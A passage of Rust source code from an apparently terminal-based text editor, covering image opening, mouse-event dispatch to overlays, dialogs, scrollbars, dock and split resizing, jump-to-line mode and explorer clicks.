            .goto(loc.line, Some(loc.col), self.editor_view());
        self.focus = Focus::Editor;
        self.status = format!("{}:{}", self.root_relative(&loc.path), loc.line);
    }

    /// Decode and show an image file in an image tab. The terminal graphics probe is deferred
    /// until the first image is opened, since querying the terminal at startup is slow and may
    /// print stray output.
    #[cfg(feature = "image")]
    fn open_image(&mut self, path: &Path) {
        // The terminal is asked about graphics on first use, not at startup.
        if self.picker.is_none()
            && let Some(probe) = self.image_probe.take()
        {
            self.picker = probe();
        }
        let Some(picker) = self.picker.as_ref() else {
            self.messages.warn(t!("msg.image_needs_terminal"));
            return;
        };
        match decode_image(path) {
            Ok(img) => {
                let proto = picker.new_resize_protocol(img);
                self.editor.open_image(path, proto);
                self.focus = Focus::Editor;
                self.status =
                    t!("status.opened_image", path = self.root_relative(path)).to_string();
            }
            Err(e) => self
                .messages
                .error(t!("msg.image_open_failed", error = e).to_string()),
        }
    }

    /// Without the `image` feature an image path can't open; say so rather than
    /// loading the file as text.
    #[cfg(not(feature = "image"))]
    fn open_image(&mut self, _path: &Path) {
        self.messages
            .warn(t!("msg.capability_missing", name = "image").to_string());
    }

    // ----- mouse ----------------------------------------------------------

    /// Handle a left click in one of the field-based tool dialogs (Color
    /// Converter, Calculator, Regex tester, Unit Converter), focusing the
    /// clicked field or running its action. Returns `true` if such a dialog was
    /// open. Extracted from [`App::try_overlay_mouse`] to keep it within the
    /// line limit.
    fn try_tool_dialog_mouse(&mut self, mouse: MouseEvent) -> bool {
        // The Color Converter dialog: a left click on a field row focuses it.
        if let Some(c) = self.color_converter.as_mut() {
            if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
                use crate::color_converter_tool::Field;
                for field in Field::ALL {
                    if self
                        .layout
                        .color_converter_rows
                        .get(field.index())
                        .is_some_and(|row| rect_contains(*row, mouse.column, mouse.row))
                    {
                        c.set_focus(field);
                        break;
                    }
                }
            }
            return true;
        }
        // The Calculator dialog: clicking the input focuses it; clicking Run
        // evaluates; clicking Insert inserts the result.
        if let Some(c) = self.calculator.as_mut() {
            if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
                use crate::calculator_tool::Focus;
                let (col, row) = (mouse.column, mouse.row);
                if rect_contains(self.layout.calculator_rects[0], col, row) {
                    c.focus = Focus::Input;
                } else if rect_contains(self.layout.calculator_rects[1], col, row) {
                    c.focus = Focus::Run;
                    c.run();
                } else if rect_contains(self.layout.calculator_rects[2], col, row) {
                    c.focus = Focus::Insert;
                    self.insert_calculator_result();
                }
            }
            return true;
        }
        // The Regex tester: a left click on a field row focuses it.
        if let Some(t) = self.regex_tester.as_mut() {
            if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
                use crate::regex_tool::Field;
                for (i, f) in [Field::Pattern, Field::Subject].into_iter().enumerate() {
                    if self
                        .layout
                        .regex_tester_rows
                        .get(i)
                        .is_some_and(|row| rect_contains(*row, mouse.column, mouse.row))
                    {
                        t.focus = f;
                        break;
                    }
                }
            }
            return true;
        }
        // The Unit Converter dialog: a left click on a row focuses it.
        if let Some(c) = self.unit_converter.as_mut() {
            if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
                use crate::unit_converter_tool::Focus;
                for (i, focus) in [Focus::Value, Focus::From, Focus::To]
                    .into_iter()
                    .enumerate()
                {
                    if self
                        .layout
                        .unit_converter_rows
                        .get(i)
                        .is_some_and(|row| rect_contains(*row, mouse.column, mouse.row))
                    {
                        c.focus = focus;
                        break;
                    }
                }
            }
            return true;
        }
        false
    }

    /// Route `mouse` to the highest-priority open overlay, returning `true` when
    /// one consumed it (overlays swallow mouse input rather than letting it fall
    /// through to the panes underneath). Extracted from [`App::on_mouse`] to keep
    /// that function within the line limit.
    /// Mouse handling for the modal overlays (welcome, context menu and the
    /// right-click that opens it, the info dialog). Split out of
    /// [`App::try_overlay_mouse`] to keep it within the line limit.
    fn try_modal_mouse(&mut self, mouse: MouseEvent) -> bool {
        // The welcome overlay is modal: the wheel scrolls it, nothing else.
        if self.welcome.is_some() {
            self.welcome_mouse(mouse);
            return true;
        }
        // The right-click context menu takes all clicks while open (a click on a
        // row runs it; a click elsewhere dismisses it).
        if self.context_menu.is_some() {
            self.context_menu_mouse(mouse);
            return true;
        }
        // A right-click in the editor opens the context menu.
        if matches!(mouse.kind, MouseEventKind::Down(MouseButton::Right))
            && rect_contains(self.layout.editor, mouse.column, mouse.row)
        {
            self.open_context_menu(mouse.column, mouse.row);
            return true;
        }
        // Overlays swallow mouse input rather than acting on panes underneath.
        // The info dialog is modal. Within a text-field dialog, clicks/drags in
        // the field select text (for copying); a left click anywhere else acts as
        // the Ok button and closes.
        if self.dialog.is_some() {
            let area = self.dialog_field_area();
            let (col, row) = (mouse.column, mouse.row);
            if rect_contains(self.layout.dialog_body, col, row)
                && let Some(ed) = self.dialog.as_mut().and_then(|d| d.editor.as_mut())
            {
                let _ = ed.mouse(mouse, &area);
            } else if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
                self.dialog = None;
            }
            return true;
        }
        false
    }

    /// Offer a mouse event to the open overlays, topmost first: modal and tool dialogs, then
    /// each list/panel overlay in turn. Returns `true` when an overlay consumed it, so the
    /// event does not also reach the panes underneath.
    fn try_overlay_mouse(&mut self, mouse: MouseEvent) -> bool {
        if self.try_modal_mouse(mouse) {
            return true;
        }
        if self.try_tool_dialog_mouse(mouse) {
            return true;
        }
        // List/panel overlays: an open one consumes the click by delegating to
        // its handler (e.g. a left click on a row highlights it).
        macro_rules! panel {
            ($field:ident, $handler:ident) => {
                if self.$field.is_some() {
                    self.$handler(mouse);
                    return true;
                }
            };
        }
        if self.terminal_visible() && self.terminal_mouse(mouse) {
            return true;
        }
        macro_rules! info_panel {
            ($accessor:ident, $handler:ident) => {
                if self.info.$accessor().is_some() {
                    self.$handler(mouse);
                    return true;
                }
            };
        }
        panel!(help, help_mouse);
        panel!(keybinding_editor, keybinding_editor_mouse);
        panel!(file_browser, file_browser_mouse);
        if self.chooser_mouse(mouse) {
            return true;
        }
        info_panel!(nerd_palette, nerd_mouse);
        info_panel!(ascii_panel, ascii_mouse);
        panel!(x11_panel, x11_mouse);
        panel!(theme_editor, theme_editor_mouse);
        panel!(undo_tree, undo_tree_mouse);
        info_panel!(media_type_panel, media_type_mouse);
        panel!(todo_tree, todo_tree_mouse);
        panel!(hl7_panel, hl7_mouse);
        panel!(fhir_bundle, fhir_bundle_mouse);
        panel!(choice_list, choice_list_mouse);
        panel!(html_panel, html_mouse);
        info_panel!(system_info, system_info_mouse);
        info_panel!(lsp_status, lsp_status_mouse);
        info_panel!(file_info, file_info_mouse);
        info_panel!(text_info, text_info_mouse);
        if let Some(p) = self.markdown_preview.as_mut() {
            match mouse.kind {
                MouseEventKind::ScrollDown => p.down(3),
                MouseEventKind::ScrollUp => p.up(3),
                _ => {}
            }
            return true;
        }
        panel!(snippets, snippets_mouse);
        panel!(vcard, vcard_mouse);
        panel!(contacts, contacts_mouse);
        panel!(spell_suggest, spell_suggest_mouse);
        panel!(git_panel, git_panel_mouse);
        panel!(git_log, git_log_mouse);
        panel!(git_graph, git_graph_mouse);
        panel!(git_rebase, git_rebase_mouse);
        panel!(oc, oc_mouse);
        panel!(outline, outline_mouse);
        panel!(conflict_list, conflict_list_mouse);
        // The find / replace box: a left click focuses the Find or Replace field.
        panel!(search, search_mouse);
        // The calendar box: a left click inserts a date-time line or a day.
        if self.visible.contains(Visible::CALENDAR) {
            self.calendar_mouse(mouse);
            return true;
        }
        // The clock box: a left click inserts the picked time row.
        if self.visible.contains(Visible::CLOCK) {
            self.clock_mouse(mouse);
            return true;
        }
        // The Pomodoro dialog: a left click on the Start/Stop/Cancel button runs
        // it (Start closes the dialog and keeps the countdown running).
        if self.visible.contains(Visible::POMODORO) {
            if let MouseEventKind::Down(MouseButton::Left) = mouse.kind
                && rect_contains(self.layout.pomodoro_button, mouse.column, mouse.row)
            {
                self.pomodoro_primary();
            }
            return true;
        }
        // Keyboard-only modal overlays swallow all mouse input rather than
        // letting a click fall through to the editor/explorer underneath.
        self.palette.is_some()
            || self.prompt.is_some()
            || self.query_replace.is_some()
            || self.workspace_search.is_some()
            || self.confirm.is_some()
            || self.unsaved.is_some()
            || self.spell_suggest.is_some()
            || self.git_panel.is_some()
            || self.chooser.branch().is_some()
            || self.dashboard.is_some()
            || self.outline.is_some()
            || self.paste.as_ref().is_some_and(|p| p.conflict.is_some())
    }

    /// Handle a press/drag on the window chrome at `(col, row)`: the vertical
    /// scrollbar, the horizontal scrollbars, a dock resize edge, or the split
    /// divider. Returns `true` if the event was consumed (a button release only
    /// clears the relevant active-drag flag and returns `false`). Extracted from
    /// [`App::on_mouse`] to keep it within the line limit.
    fn try_chrome_mouse(&mut self, mouse: MouseEvent, col: u16, row: u16) -> bool {
        // Editor scrollbar: press the thumb/track to jump there, then drag to
        // scroll. The drag continues even if the pointer leaves the 1-column
        // track (tracked by `scrollbar_active`), and ends on button release.
        match mouse.kind {
            MouseEventKind::Down(MouseButton::Left)
                if rect_contains(self.layout.minimap, col, row) =>
            {
                self.minimap_click(row);
                return true;
            }
            MouseEventKind::Down(MouseButton::Left)
                if rect_contains(self.layout.scrollbar, col, row) =>
            {
                self.flags.insert(AppFlags::SCROLLBAR_ACTIVE);
                self.scrollbar_drag(row);
                return true;
            }
            MouseEventKind::Drag(MouseButton::Left)
                if self.flags.contains(AppFlags::SCROLLBAR_ACTIVE) =>
            {
                self.scrollbar_drag(row);
                return true;
            }
            MouseEventKind::Up(MouseButton::Left) => {
                self.flags.remove(AppFlags::SCROLLBAR_ACTIVE);
            }
            _ => {}
        }

        // Horizontal scrollbars (editor + docks): press the track to jump there,
        // then drag to scroll. Tracked by `hbar_active` so the drag continues off
        // the one-row track.
        let hbars = [
            (self.layout.editor_hscrollbar, HBar::Editor),
            (self.layout.explorer_hscrollbar, HBar::Explorer),
            (self.layout.messages_hscrollbar, HBar::Messages),
            (self.layout.bottom_hscrollbar, HBar::Bottom),
        ];
        match mouse.kind {
            MouseEventKind::Down(MouseButton::Left) => {
                for (rect, target) in hbars {
                    if rect.width > 0 && rect_contains(rect, col, row) {
                        self.hbar_active = Some(target);
                        self.hbar_drag(target, col);
                        return true;
                    }
                }
            }
            MouseEventKind::Drag(MouseButton::Left) => {
                if let Some(target) = self.hbar_active {
                    self.hbar_drag(target, col);
                    return true;
                }
            }
            MouseEventKind::Up(MouseButton::Left) => self.hbar_active = None,
            _ => {}
        }

        self.try_chrome_resize_mouse(mouse, col, row)
    }

    /// The second half of [`App::try_chrome_mouse`]: dock-resize-edge and
    /// split-divider press/drag. Split out to keep that function within the
    /// line limit.
    fn try_chrome_resize_mouse(&mut self, mouse: MouseEvent, col: u16, row: u16) -> bool {
        // Dock resizing: press a dock's inner edge (the explorer's right border
        // or the messages drawer's left border) and drag to resize it. The drag
        // continues even if the pointer drifts off that column.
        // Edges only exist once a render has recorded the dock's rectangle; a
        // zeroed (never-drawn) rect would otherwise claim row/column 0.
        let left_edge = (self.visible.contains(Visible::EXPLORER)
            && self.layout.explorer.width > 0)
            .then(|| {
                if crate::ui::layout_mirrored(self) {
                    self.layout.explorer.x
                } else {
                    self.layout.explorer.right().minus(1)
                }
            });
        let right_edge = (self.visible.contains(Visible::MESSAGES)
            && self.layout.messages.width > 0)
            .then(|| {
                if crate::ui::layout_mirrored(self) {
                    self.layout.messages.right().minus(1)
                } else {
                    self.layout.messages.x
                }
            });
        // The bottom dock's top edge (its top border row), draggable to resize.
        let bottom_edge = (self.visible.contains(Visible::BOTTOM_DOCK)
            && self.layout.bottom_dock.height > 0)
            .then_some(self.layout.bottom_dock.y);
        match mouse.kind {
            // The bottom edge is a row, so check it first (a column edge could
            // otherwise win on that row).
            MouseEventKind::Down(MouseButton::Left) if Some(row) == bottom_edge => {
                self.dock_resize = Some(DockResize::Bottom);
                return true;
            }
            MouseEventKind::Down(MouseButton::Left) if Some(col) == left_edge => {
                self.dock_resize = Some(DockResize::Left);
                return true;
            }
            MouseEventKind::Down(MouseButton::Left) if Some(col) == right_edge => {
                self.dock_resize = Some(DockResize::Right);
                return true;
            }
            MouseEventKind::Drag(MouseButton::Left) if self.dock_resize.is_some() => {
                if matches!(self.dock_resize, Some(DockResize::Bottom)) {
                    self.resize_bottom_dock(row);
                } else {
                    self.resize_dock(col);
                }
                return true;
            }
            MouseEventKind::Up(MouseButton::Left) => self.dock_resize = None,
            _ => {}
        }

        // Split divider: press and drag to change the pane ratio. The press hits a
        // divider when `resize_split_at` reports it resized one.
        match mouse.kind {
            MouseEventKind::Down(MouseButton::Left)
                if self.editor.is_split()
                    && self
                        .editor
                        .resize_split_at(self.layout.editor_region, col, row) =>
            {
                self.flags.insert(AppFlags::SPLIT_RESIZE);
                return true;
            }
            MouseEventKind::Drag(MouseButton::Left)
                if self.flags.contains(AppFlags::SPLIT_RESIZE) =>
            {
                self.resize_split(col, row);
                return true;
            }
            MouseEventKind::Up(MouseButton::Left) => {
                self.flags.remove(AppFlags::SPLIT_RESIZE);
            }
            _ => {}
        }
        false
    }

    /// T581: an editor drag follows the pointer anywhere, so a selection
    /// keeps extending and scrolling after it leaves the text area. Returns
    /// whether the event was consumed.
    fn try_editor_drag_mouse(&mut self, mouse: MouseEvent) -> bool {
        if !self.flags.contains(AppFlags::EDITOR_DRAG) {
            return false;
        }
        match mouse.kind {
            MouseEventKind::Drag(MouseButton::Left) => {
                self.editor_mouse(mouse);
                true
            }
            MouseEventKind::Up(MouseButton::Left) => {
                self.flags.remove(AppFlags::EDITOR_DRAG);
                self.editor_mouse(mouse);
                true
            }
            _ => {
                self.flags.remove(AppFlags::EDITOR_DRAG);
                false
            }
        }
    }

    /// Handle a mouse event, dispatching to whichever pane it lands in.
    pub fn on_mouse(&mut self, mouse: MouseEvent) {
        // A local scroll or click ends Cowork follow mode (T693).
        if matches!(
            mouse.kind,
            MouseEventKind::ScrollUp | MouseEventKind::ScrollDown | MouseEventKind::Down(_)
        ) {
            self.cowork_local_input();
        }
        self.dispatch_mouse(mouse);
    }

    /// The real mouse dispatch, wrapped by [`Self::on_mouse`] above.
    fn dispatch_mouse(&mut self, mouse: MouseEvent) {
        if self.try_overlay_mouse(mouse) {
            return;
        }
        if self.try_editor_drag_mouse(mouse) {
            return;
        }
        let (col, row) = (mouse.column, mouse.row);

        // Clicking the status-bar git/branch indicator opens the Git panel.
        if matches!(mouse.kind, MouseEventKind::Down(MouseButton::Left))
            && rect_contains(self.layout.git_status_bar, col, row)
        {
            self.run_action("git.changes");
            return;
        }

        if self.try_chrome_mouse(mouse, col, row) {
            return;
        }

        // While a menu is open, a left click runs the dropdown item under the
        // pointer, switches menus when on the bar, or closes the menu when
        // clicked away. Moving the pointer (hover, or drag from the bar) follows
        // the selection without committing.
        if self.menu.is_open() {
            match mouse.kind {
                MouseEventKind::Down(MouseButton::Left) => self.menu_mouse(col, row),
                MouseEventKind::Moved | MouseEventKind::Drag(MouseButton::Left) => {
                    self.menu_hover(col, row);
                }
                // The wheel scrolls a long (sub)menu by moving the highlight,
                // which the renderer keeps in view.
                MouseEventKind::ScrollDown => {
                    self.menu.down();
                    self.preview_current_theme();
                }
                MouseEventKind::ScrollUp => {
                    self.menu.up();
                    self.preview_current_theme();
                }
                _ => {}
            }
            return;
        }

        // Plain pointer motion only drives the open menu above. Ignore it
        // elsewhere so hovering a pane never steals focus or moves the cursor.
        if matches!(mouse.kind, MouseEventKind::Moved) {
            return;
        }

        if rect_contains(self.layout.menu, col, row) {
            if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
                self.menu_click(col);
            }
            return;
        }
        if self.visible.contains(Visible::EXPLORER) && rect_contains(self.layout.explorer, col, row)
        {
            self.explorer_mouse(mouse);
            return;
        }
        if rect_contains(self.layout.tabs, col, row) {
            if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
                self.tab_click(col);
            }
            return;
        }
        // Split panes: a click focuses the pane under the pointer, then maps the
        // click within it.
        if self.editor.is_split()
            && self
                .editor
                .focus_pane_at(self.layout.editor_region, col, row)
        {
            self.refresh_focused_pane_rect();
            self.editor_mouse(mouse);
            return;
        }
        if rect_contains(self.layout.editor, col, row) {
            self.editor_mouse(mouse);
            return;
        }
        if self.visible.contains(Visible::MESSAGES) && rect_contains(self.layout.messages, col, row)
        {
            self.messages_mouse(mouse);
            return;
        }
        if self.im.open && rect_contains(self.layout.im, col, row) {
            self.im_mouse(mouse);
            return;
        }
        if self.settings.secondary_panels.show_outline_dock
            && rect_contains(self.layout.outline_dock, col, row)
            && matches!(mouse.kind, MouseEventKind::Down(MouseButton::Left))
        {
            let r = self.layout.outline_dock;
            self.outline_dock_click(usize::from(row.minus(r.y)));
            return;
        }
        if self.visible.contains(Visible::TEST_PANEL)
            && rect_contains(self.layout.test_panel, col, row)
            && matches!(mouse.kind, MouseEventKind::Down(MouseButton::Left))
        {
            let r = self.layout.test_panel;
            let idx = usize::from(row.minus(r.y));
            if idx < self.test_cases().len() {
                self.jump_to_test(idx);
            }
            return;
        }
        if self.visible.contains(Visible::BOTTOM_DOCK)
            && rect_contains(self.layout.bottom_dock, col, row)
        {
            self.bottomdock_mouse(mouse);
        }
    }

    /// A left click focuses the bottom dock (and jumps to a `path:line` location
    /// on the clicked line, if any); the wheel scrolls it.
    fn bottomdock_mouse(&mut self, mouse: MouseEvent) {
        let a = self.layout.bottom_dock;
        let total = self.bottom_dock.lines.len();
        let viewport = usize::from(a.height.minus(1));
        let sb_shown = self.settings.viewport.show_scrollbar && total > viewport && a.width > 1;
        let sb_col = a.x.plus(a.width.minus(1));
        if sb_shown
            && mouse.column == sb_col
            && matches!(
                mouse.kind,
                MouseEventKind::Down(MouseButton::Left) | MouseEventKind::Drag(MouseButton::Left)
            )
        {
            self.focus = Focus::BottomDock;
            let sb_rect = Rect {
                x: sb_col,
                y: a.y.plus(1),
                width: 1,
                height: a.height.minus(1),
            };
            self.bottom_dock.scroll =
                crate::ui::scrollbar_pos_from_row(sb_rect, mouse.row, total.minus(viewport));
            return;
        }
        match mouse.kind {
            MouseEventKind::Down(MouseButton::Left) => {
                self.focus = Focus::BottomDock;
                self.bottomdock_open_at(mouse.row);
            }
            MouseEventKind::ScrollUp => self.bottom_dock.scroll_up(3),
            MouseEventKind::ScrollDown => {
                let page = usize::from(self.layout.bottom_dock.height.minus(1)).max(1);
                self.bottom_dock.scroll_down(3, page);
            }
            _ => {}
        }
    }

    /// If the clicked dock line names a `path:line[:col]` location (e.g. a build
    /// error or grep hit), open that file there.
    fn bottomdock_open_at(&mut self, row: u16) {
        let area = self.layout.bottom_dock;
        if row <= area.y {
            return; // the top border row
        }
        let inner_h = usize::from(area.height.minus(1));
        let idx = usize::from(row.minus(area.y).minus(1));
        let Some(line) = self.bottom_dock.visible(inner_h).get(idx).cloned() else {
            return;
        };
        // The problem matchers' patterns first (a rustc ` --> ` arrow, a
        // Python frame, ...), resolved against the last run's cwd (T632).
        if let Some((path, line_no, col)) = self.dock_line_location(&line) {
            self.with_jump(|s| {
                if s.open_target(&path) {
                    let area = s.editor_view();
                    s.editor.goto(line_no, col, area);
                }
                s.focus = Focus::Editor;
            });
            return;
        }
        // Search rows append ": preview text" after the path:line:col target.
        let location = line.split_once(": ").map_or(line.as_str(), |(loc, _)| loc);
        let (path, target) = palette::parse_path_target(location.trim());
        let (Some((line_no, col)), false) = (target, path.is_empty()) else {
            return;
        };
        let path = self.resolve(&path);
        if crate::authority::current().is_file(&path) {
            self.with_jump(|s| {
                if s.open_target(&path) {
                    let area = s.editor_view();
                    s.editor.goto(line_no, Some(col), area);
                }
                s.focus = Focus::Editor;
            });
        }
    }

    /// Enter jump-to-line mode: assign a short label to each visible line.
    fn open_jump(&mut self) {
        let height = usize::from(self.layout.editor.height);
        if height == 0 {
            return;
        }
        let top = self.editor.top_visible_line();
        let total = self
            .editor
            .active_tab()
            .map_or(0, |t| t.text().lines().count().max(1));
        let labels: Vec<(String, usize)> = (0..height)
            .map(|r| top.plus(r))
            .take_while(|&line| line < total)
            .enumerate()
            .map(|(i, line)| (jump_label(i), line))
            .collect();
        if labels.is_empty() {
            return;
        }
        self.jump = Some(JumpMode {
            labels,
            typed: String::new(),
        });
        // The focus moves to the editor only when a label is typed: Esc
        // leaves it on the pane that had it (T925, spec/accessibility § 5).
    }

    /// Handle a key while jump-to-line mode is active. Returns `true` if consumed.
    /// Esc or any non-character key cancels; a character extends the typed prefix,
    /// jumping when it matches a label and staying only while a match is possible.
    fn jump_key(&mut self, key: KeyEvent) -> bool {
        let Some(mut jm) = self.jump.take() else {
            return false;
        };
        let KeyCode::Char(c) = key.code else {
            return true;
        }; // Esc/other: cancelled
        jm.typed.push(c);
        if let Some((_, line)) = jm.labels.iter().find(|(label, _)| *label == jm.typed) {
            let line = *line;
            let area = self.editor_view();
            self.editor.goto(line.plus(1), None, area); // goto is 1-based
            self.focus = Focus::Editor;
        } else if jm
            .labels
            .iter()
            .any(|(label, _)| label.starts_with(&jm.typed))
        {
            self.jump = Some(jm); // keep waiting: the prefix can still match
        }
        true
    }

    /// Jump to the source line corresponding to a click at minimap `row`.
    fn minimap_click(&mut self, row: u16) {
        let mm = self.layout.minimap;
        if mm.height == 0 {
            return;
        }
        let rel = usize::from(row.minus(mm.y));
        let total = self
            .editor
            .active_tab()
            .map_or(1, |t| t.text().lines().count().max(1));
        let line = rel
            .times(total)
            .quot(usize::from(mm.height))
            .min(total.minus(1));
        let area = self.editor_view();
        self.editor.goto(line.plus(1), None, area); // goto is 1-based
        self.focus = Focus::Editor;
    }

    /// Scroll the editor to the line corresponding to a scrollbar row `row`.
    ///
    /// The scrollbar thumb tracks the cursor line, so dragging maps the pointer's
    /// position along the track to a target line and moves the cursor there,
    /// which scrolls the view (and the thumb) to match.
    fn scrollbar_drag(&mut self, row: u16) {
        let sb = self.layout.scrollbar;
        if sb.height == 0 {
            return;
        }
        let total = self.editor.active_line_count().max(1);
        // Fraction of the track the pointer is at, mapped to a 1-based line.
        let rel = usize::from(row.minus(sb.y).min(sb.height.minus(1)));
        let denom = usize::from((sb.height.minus(1)).max(1));
        let line = (rel.times(total.minus(1)).quot(denom)).plus(1);
        let area = self.editor_view();
        self.editor.goto(line, None, area);
        self.focus = Focus::Editor;
    }

    /// Set a view's horizontal scroll offset from a pointer column `col` on its
    /// horizontal scrollbar.
    fn hbar_drag(&mut self, target: HBar, col: u16) {
        let (rect, max) = match target {
            HBar::Editor => (self.layout.editor_hscrollbar, self.editor_hmax),
            HBar::Explorer => (self.layout.explorer_hscrollbar, self.explorer_hmax),
            HBar::Messages => (self.layout.messages_hscrollbar, self.messages_hmax),
            HBar::Bottom => (self.layout.bottom_hscrollbar, self.bottom_hmax),
        };
        let pos = crate::ui::scrollbar_pos_from_col(rect, col, max);
        match target {
            HBar::Editor => {
                if let Some(tab) = self.editor.active_tab_mut() {
                    tab.editor.set_offset_x(pos);
                }
            }
            HBar::Explorer => self.explorer_hscroll = pos,
            HBar::Messages => self.messages_hscroll = pos,
            HBar::Bottom => self.bottom_hscroll = pos,
        }
    }

    /// Resize the dock currently being dragged so its edge follows column `col`,
    /// keeping at least a minimum dock width and leaving room for the editor.
    fn resize_dock(&mut self, col: u16) {
        // Narrowest a side dock may be dragged to, and the width always kept for the editor.
        const MIN_DOCK: u16 = 12;
        const MIN_EDITOR: u16 = 20;
        let full = self.layout.menu.width; // the menu bar spans the full width
        match self.dock_resize {
            Some(DockResize::Left) => {
                let other = if self.visible.contains(Visible::MESSAGES) {
                    self.settings.messages_width
                } else {
                    0
                };
                let max = full.minus(MIN_EDITOR.plus(other)).max(MIN_DOCK);
                let w = if crate::ui::layout_mirrored(self) {
                    self.layout.explorer.right().minus(col)
                } else {
                    col.minus(self.layout.explorer.x).plus(1)
                }
                .clamp(MIN_DOCK, max);
                self.settings.explorer_width = w;
            }
            Some(DockResize::Right) => {
                let other = if self.visible.contains(Visible::EXPLORER) {
                    self.settings.explorer_width
                } else {
                    0
                };
                let max = full.minus(MIN_EDITOR.plus(other)).max(MIN_DOCK);
                let w = if crate::ui::layout_mirrored(self) {
                    col.minus(self.layout.messages.x).plus(1)
                } else {
                    self.layout.messages.right().minus(col)
                }
                .clamp(MIN_DOCK, max);
                self.settings.messages_width = w;
            }
            Some(DockResize::Bottom) | None => {}
        }
    }

    /// Resize the bottom dock so its top edge follows `row`, keeping at least a
    /// minimum dock height and a minimum body above it.
    fn resize_bottom_dock(&mut self, row: u16) {
        // Shortest the bottom dock may be dragged to, and the rows always kept for the body
        // above it.
        const MIN_DOCK: u16 = 3;
        const MIN_BODY: u16 = 3;
        let bottom = self.layout.bottom_dock.bottom(); // boundary above the status bar
        let body_top = self.layout.menu.bottom(); // first body row (below the menu)
        let max = bottom.minus(body_top).minus(MIN_BODY).max(MIN_DOCK);
        let h = bottom.minus(row).clamp(MIN_DOCK, max);
        self.settings.bottom_dock_height = h;
    }

    /// After a click moved the focus to another split pane, point
    /// `layout.editor` (what mouse mapping uses, otherwise only updated by the
    /// next draw) at that pane's text area, the same rectangle `draw_pane`
    /// gives it.
    fn refresh_focused_pane_rect(&mut self) {
        self.focus = Focus::Editor;
        let focused = self.editor.focused_leaf();
        let region = self.layout.editor_region;
        let Some(pane) = self
            .editor
            .split_layout(region)
            .into_iter()
            .find(|p| p.leaf == focused)
        else {
            return;
        };
        let mut rect = pane.rect;
        if self.visible.contains(Visible::SCROLLBAR) && rect.width > 1 {
            rect.width = rect.width.minus(1);
        }
        self.layout.editor = rect;
    }

    /// Resize the split whose divider is under the pointer, as a percentage of
    /// that split's area (clamped to 10..=90).
    fn resize_split(&mut self, col: u16, row: u16) {
        let r = self.layout.editor_region;
        self.editor.resize_split_at(r, col, row);
    }

    /// Focus the split pane at in-order leaf index `idx` (clamped), making its tab
    /// active and directing cursor/mouse mapping at its rect.
    fn focus_split_pane(&mut self, idx: usize) {
        let last = self
            .editor
            .split_layout(self.layout.editor_region)
            .len()
            .minus(1);
        self.editor.focus_leaf(idx.min(last));
        self.focus = Focus::Editor;
    }

    /// Whether an editor drag is in progress (T581), so the main loop polls
    /// fast enough to autoscroll a held pointer.
    #[must_use]
    pub fn editor_drag_active(&self) -> bool {
        self.flags.contains(AppFlags::EDITOR_DRAG)
    }

    /// Timer tick for an editor drag (T581): terminals report drag only on
    /// motion, so a held pointer outside the view keeps scrolling from here.
    pub fn poll_editor_drag(&mut self) {
        if !self.flags.contains(AppFlags::EDITOR_DRAG) {
            return;
        }
        let area = self.layout.editor;
        if let Some(t) = self.editor.active_tab_mut() {
            t.editor.autoscroll_tick(&area);
        }
    }

    /// Handle a mouse event over the editor: focuses it; Ctrl/Cmd+click follows a document
    /// link; Alt+click adds a caret; a plain press collapses extra carets and promotes a
    /// preview tab; everything else is passed to the editor core (selection, drag, wheel).
    fn editor_mouse(&mut self, mouse: MouseEvent) {
        self.focus = Focus::Editor;
        // The review's two-pane view maps pointer rows onto its own rows.
        #[cfg(feature = "git")]
        if self.review_mouse(mouse) {
            return;
        }
        if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
            self.flags.insert(AppFlags::EDITOR_DRAG);
        }
        let area = self.layout.editor;
        let alt = mouse.modifiers.contains(vix_input::KeyModifiers::ALT);
        if let MouseEventKind::Down(MouseButton::Left) = mouse.kind {
            // Alt+click adds an extra caret; a plain click collapses to one.
            // Ctrl/Cmd+click on a document link opens it (T621).
            let open_mod = mouse
                .modifiers
                .intersects(vix_input::KeyModifiers::CONTROL | vix_input::KeyModifiers::SUPER);
            if open_mod && self.open_link_at_mouse(mouse.column, mouse.row) {
                return;
            }
            if alt {
                if let Some(t) = self.editor.active_tab_mut()
                    && let Some(pos) = t.editor.cursor_from_mouse(mouse.column, mouse.row, &area)
                {
                    t.editor.add_caret_at(pos);
                }
                return;
            }
            if let Some(t) = self.editor.active_tab_mut() {
                t.preview = false;
                t.editor.clear_carets();
            }
        }
        if let Some(t) = self.editor.active_tab_mut() {
            let _ = t.editor.mouse(mouse, &area);
        }
    }

    /// Handle a mouse event over the explorer: the scrollbar column scrolls by moving the
    /// selection; wheel moves the selection; a click selects, toggles a directory, previews a
    /// file, and a second click on an already selected file opens it for real.
    fn explorer_mouse(&mut self, mouse: MouseEvent) {
        let a = self.layout.explorer;
        let inner_top = a.y.plus(1); // inside the border
        // Pressing or dragging the scrollbar (rightmost inner column) scrolls the
        // tree instead of selecting a row.
        let total = self.explorer.nodes.len();
        let viewport = usize::from(a.height.minus(1));
        let sb_shown = self.settings.viewport.show_scrollbar && total > viewport && a.width > 1;
        let sb_col = a.x.plus(a.width.minus(2));
        if sb_shown
            && mouse.column == sb_col
            && matches!(
                mouse.kind,
                MouseEventKind::Down(MouseButton::Left) | MouseEventKind::Drag(MouseButton::Left)
            )
        {
            self.focus = Focus::Explorer;
            let sb_rect = Rect {
                x: sb_col,
                y: inner_top,
                width: 1,
                height: a.height.minus(1),
            };
            // The thumb tracks the selection, so map the drag to a selected row;
            // `ensure_visible` (in draw) scrolls the view to follow it.
            self.explorer.selected =
                crate::ui::scrollbar_pos_from_row(sb_rect, mouse.row, total.minus(1));
            return;
        }
        match mouse.kind {
            MouseEventKind::ScrollUp => {
                self.explorer.up();
            }
            MouseEventKind::ScrollDown => {
                self.explorer.down();
            }
            MouseEventKind::Down(MouseButton::Left) => {
                self.focus = Focus::Explorer;
                if mouse.row < inner_top {
                    return;
                }
                let idx = self
                    .explorer
                    .top
                    .plus(usize::from(mouse.row.minus(inner_top)));
                if idx < self.explorer.nodes.len() {
                    let was_selected = self.explorer.selected == idx;
                    self.explorer.selected = idx;
                    let is_dir = self.explorer.nodes.get(idx).is_some_and(|n| n.is_dir);
                    if was_selected && !is_dir {
                        // Second click on the same file promotes to a real tab.
